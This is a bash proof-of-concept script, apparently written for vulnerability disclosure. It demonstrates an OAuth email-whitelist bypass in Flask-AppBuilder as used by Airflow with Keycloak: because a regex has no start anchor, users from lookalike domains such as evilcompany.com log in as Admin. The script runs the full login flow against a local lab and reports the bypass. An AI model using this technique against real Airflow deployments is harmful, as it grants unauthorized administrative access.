#!/bin/bash
set -e

RED='\033[91m'
GREEN='\033[92m'
YELLOW='\033[93m'
BOLD='\033[1m'
CYAN='\033[96m'
RESET='\033[0m'

AIRFLOW="http://localhost:18080"
KEYCLOAK_EXT="http://localhost:28080"
REALM="airflow"
CLIENT_ID="airflow"

# Keycloak internal hostname → host-accessible URL
kc_rewrite() {
    echo "$1" | sed 's|http://keycloak:8080|http://localhost:28080|g'
}

echo -e "${BOLD}============================================${RESET}"
echo -e "${BOLD} FAB OAuth Whitelist Bypass — PoC${RESET}"
echo -e "${BOLD}============================================${RESET}"
echo
echo -e "Target:    Airflow @ ${AIRFLOW}"
echo -e "Whitelist: ${CYAN}oauth_whitelists = {\"keycloak\": [\"company.com\"]}${RESET}"
echo -e "Expected:  only @company.com emails should access Airflow"
echo

# Check services
if ! curl -sf "${AIRFLOW}/login/" >/dev/null 2>&1; then
    echo -e "${RED}[!] Airflow not running. Run ./setup.sh first.${RESET}"
    exit 1
fi
if ! curl -sf "${KEYCLOAK_EXT}/realms/airflow" >/dev/null 2>&1; then
    echo -e "${RED}[!] Keycloak not running. Run ./setup.sh first${RESET}"
    exit 1
fi

attempt_login() {
    local username="$1"
    local password="$2"
    local email="$3"
    local label="$4"
    local expected="$5"

    local cookie_jar=$(mktemp)

    # Step 1: Hit Airflow's OAuth login endpoint — get 302 to Keycloak
    local redir_url=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - \
        "${AIRFLOW}/login/keycloak" 2>/dev/null \
        | grep -i "^Location:" | tr -d '\r' | sed 's/Location: //')

    if [ -z "$redir_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}no redirect${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Rewrite internal Keycloak URL to host-accessible URL
    redir_url=$(kc_rewrite "$redir_url")

    # Step 2: Fetch Keycloak login page, extract form action
    local login_page=$(curl -s -c "$cookie_jar" -b "$cookie_jar" "$redir_url" 2>/dev/null)
    local action_url=$(echo "$login_page" | grep -o 'action="[^"]*"' | head -1 | cut -d'"' -f2 | sed 's/&amp;/\&/g')

    if [ -z "$action_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}no login form${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Rewrite form action URL too
    action_url=$(kc_rewrite "$action_url")

    # Step 3: Submit credentials to Keycloak — get 302 back to Airflow callback
    local auth_headers=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - -o /dev/null \
        --form-string "username=${username}" \
        --form-string "password=${password}" \
        "$action_url" 2>/dev/null)

    local callback_url=$(echo "$auth_headers" | grep -i "^Location:" | tr -d '\r' | sed 's/Location: //')

    if [ -z "$callback_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}auth failed${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Step 4: Follow callback to Airflow — this triggers the whitelist check
    local cb_headers=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - -o /dev/null \
        "$callback_url" 2>/dev/null)

    local final_redir=$(echo "$cb_headers" | grep -i "^Location:" | tail -1 | tr -d '\r' | sed 's/Location: //')

    # Determine if we got in or were sent back to login
    local got_in="false"
    if [ -n "$final_redir" ]; then
        if echo "$final_redir" | grep -q "/login"; then
            got_in="false"
        else
            got_in="true"
            # Follow the final redirect
            if [[ "$final_redir" == /* ]]; then
                final_redir="${AIRFLOW}${final_redir}"
            fi
            curl -s -c "$cookie_jar" -b "$cookie_jar" "$final_redir" >/dev/null 2>&1
        fi
    else
        # No redirect means we might have landed on a page directly
        local cb_code=$(echo "$cb_headers" | grep "^HTTP" | tail -1 | awk '{print $2}')
        if [ "$cb_code" = "200" ]; then
            got_in="true"
        fi
    fi

    # If logged in, check role via CLI (most reliable)
    local role="Admin"
    if [ "$got_in" = "true" ]; then
        local cli_role=$(docker exec fab-oauth-bypass-airflow-webserver-1 \
            airflow users list 2>/dev/null | grep "$email" | awk -F'|' '{print $NF}' | tr -d ' ')
        [ -n "$cli_role" ] && role="$cli_role"
        curl -s -c "$cookie_jar" -b "$cookie_jar" "${AIRFLOW}/logout/" >/dev/null 2>&1
    fi

    # Print result
    local status_icon=""
    if [ "$got_in" = "true" ] && [ "$expected" = "blocked" ]; then
        status_icon="${RED}${BOLD}BYPASS → ${role}${RESET}"
    elif [ "$got_in" = "true" ] && [ "$expected" = "allowed" ]; then
        status_icon="${GREEN}OK (${role})${RESET}"
    elif [ "$got_in" = "false" ] && [ "$expected" = "blocked" ]; then
        status_icon="${GREEN}BLOCKED${RESET}"
    else
        status_icon="${YELLOW}UNEXPECTED${RESET}"
    fi

    printf "  %-40s %-6s %s\n" "$email" "$([ "$got_in" = "true" ] && echo "IN" || echo "OUT")" "$(echo -e "$status_icon")"

    rm -f "$cookie_jar"
    [ "$got_in" = "true" ] && [ "$expected" = "blocked" ] && return 1
    return 0
}

echo -e "${BOLD}Email                                    Access Status${RESET}"
echo    "------------------------------------------------------------------------"

bypasses=0

attempt_login "legit"    "password" "legit@company.com"          "employee"   "allowed" || true
attempt_login "attacker" "password" "attacker@evilcompany.com"   "attacker"   "blocked" || bypasses=$((bypasses + 1))
attempt_login "hacker"   "password" "hacker@notcompany.com"      "attacker2"  "blocked" || bypasses=$((bypasses + 1))

echo
if [ $bypasses -gt 0 ]; then
    echo -e "${RED}${BOLD}[!] ${bypasses} unauthorized login(s) — whitelist bypassed${RESET}"
    echo -e "${RED}    Attacker bought evilcompany.com → full Airflow Admin${RESET}"
    echo
    echo -e "${CYAN}Root cause:${RESET}"
    echo -e "  flask_appbuilder/security/views.py:748"
    echo -e "  re.search(\"company.com\$\", \"attacker@evilcompany.com\") → ${RED}MATCH${RESET}"
    echo -e "  Suffix match — no start anchor on the regex"
else
    echo -e "${GREEN}No bypasses detected${RESET}"
fi

echo
exit $bypasses
